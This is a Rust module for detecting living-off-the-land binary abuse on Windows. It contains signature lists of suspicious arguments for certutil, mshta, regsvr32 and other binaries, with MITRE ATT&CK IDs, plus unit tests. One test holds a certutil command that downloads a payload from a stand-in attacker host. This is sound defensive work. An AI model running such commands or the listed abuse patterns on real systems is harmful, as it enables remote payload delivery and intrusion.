//! LOLBin (Living-off-the-Land Binary) detection.

use serde::{Deserialize, Serialize};

/// Known LOLBins with their abuse patterns.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LolbinSignature {
    /// Binary name.
    pub binary: String,
    /// Suspicious argument patterns.
    pub suspicious_args: Vec<String>,
    /// MITRE ATT&CK technique IDs.
    pub mitre_techniques: Vec<String>,
    /// Description of the abuse pattern.
    pub description: String,
    /// Risk level (0.0–1.0).
    pub risk: f64,
}

/// Result of LOLBin analysis.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LolbinMatch {
    /// The matched signature.
    pub signature: LolbinSignature,
    /// Matched arguments from the command line.
    pub matched_args: Vec<String>,
    /// Confidence score.
    pub confidence: f64,
}

/// Load built-in LOLBin signatures.
pub fn builtin_signatures() -> Vec<LolbinSignature> {
    vec![
        LolbinSignature {
            binary: "certutil.exe".to_string(),
            suspicious_args: vec!["-urlcache".to_string(), "-split".to_string(), "-decode".to_string(), "-encode".to_string()],
            mitre_techniques: vec!["T1105".to_string(), "T1140".to_string()],
            description: "CertUtil used for file download or decode".to_string(), risk: 0.85,
        },
        LolbinSignature {
            binary: "mshta.exe".to_string(),
            suspicious_args: vec!["javascript:".to_string(), "vbscript:".to_string(), "http".to_string()],
            mitre_techniques: vec!["T1218.005".to_string()],
            description: "MSHTA executing scripts or remote content".to_string(), risk: 0.9,
        },
        LolbinSignature {
            binary: "regsvr32.exe".to_string(),
            suspicious_args: vec!["/s".to_string(), "/u".to_string(), "scrobj.dll".to_string(), "http".to_string()],
            mitre_techniques: vec!["T1218.010".to_string()],
            description: "Regsvr32 Squiblydoo attack".to_string(), risk: 0.9,
        },
        LolbinSignature {
            binary: "rundll32.exe".to_string(),
            suspicious_args: vec!["javascript:".to_string(), "shell32.dll".to_string(), "comsvcs.dll".to_string()],
            mitre_techniques: vec!["T1218.011".to_string()],
            description: "Rundll32 proxy execution".to_string(), risk: 0.8,
        },
        LolbinSignature {
            binary: "bitsadmin.exe".to_string(),
            suspicious_args: vec!["/transfer".to_string(), "/create".to_string(), "/addfile".to_string()],
            mitre_techniques: vec!["T1197".to_string()],
            description: "BITS job for file download".to_string(), risk: 0.75,
        },
        LolbinSignature {
            binary: "wmic.exe".to_string(),
            suspicious_args: vec!["process".to_string(), "call".to_string(), "create".to_string(), "/node:".to_string()],
            mitre_techniques: vec!["T1047".to_string()],
            description: "WMI remote process creation".to_string(), risk: 0.8,
        },
        LolbinSignature {
            binary: "cscript.exe".to_string(),
            suspicious_args: vec!["http".to_string(), "//e:".to_string(), "//b".to_string()],
            mitre_techniques: vec!["T1059.005".to_string()],
            description: "CScript executing remote or obfuscated scripts".to_string(), risk: 0.7,
        },
        LolbinSignature {
            binary: "wscript.exe".to_string(),
            suspicious_args: vec!["http".to_string(), "//e:".to_string(), "//b".to_string()],
            mitre_techniques: vec!["T1059.005".to_string()],
            description: "WScript executing remote or obfuscated scripts".to_string(), risk: 0.7,
        },
        LolbinSignature {
            binary: "msiexec.exe".to_string(),
            suspicious_args: vec!["/q".to_string(), "http".to_string(), "/i".to_string()],
            mitre_techniques: vec!["T1218.007".to_string()],
            description: "MSIExec installing remote package".to_string(), risk: 0.8,
        },
        LolbinSignature {
            binary: "installutil.exe".to_string(),
            suspicious_args: vec!["/logfile=".to_string(), "/logtoconsole=false".to_string()],
            mitre_techniques: vec!["T1218.004".to_string()],
            description: "InstallUtil .NET execution bypass".to_string(), risk: 0.85,
        },
    ]
}

/// Detect LOLBin usage in a command line.
pub fn detect_lolbin(executable: &str, command_line: &str) -> Vec<LolbinMatch> {
    let exe_lower = executable.to_lowercase();
    let cmd_lower = command_line.to_lowercase();
    let mut matches = Vec::new();

    for sig in builtin_signatures() {
        if !exe_lower.contains(&sig.binary.to_lowercase()) {
            continue;
        }
        let matched: Vec<String> = sig.suspicious_args.iter()
            .filter(|arg| cmd_lower.contains(&arg.to_lowercase()))
            .cloned()
            .collect();
        if !matched.is_empty() {
            let confidence = matched.len() as f64 / sig.suspicious_args.len() as f64;
            matches.push(LolbinMatch {
                signature: sig,
                matched_args: matched,
                confidence: f64::min(confidence, 1.0),
            });
        }
    }
    matches
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_certutil_download() {
        let matches = detect_lolbin("certutil.exe", "certutil.exe -urlcache -split -f http://evil.com/payload.exe");
        assert!(!matches.is_empty());
        assert!(matches[0].confidence > 0.3);
    }

    #[test]
    fn test_normal_exe() {
        let matches = detect_lolbin("notepad.exe", "notepad.exe test.txt");
        assert!(matches.is_empty());
    }

    #[test]
    fn test_builtin_count() {
        assert!(builtin_signatures().len() >= 10);
    }
}
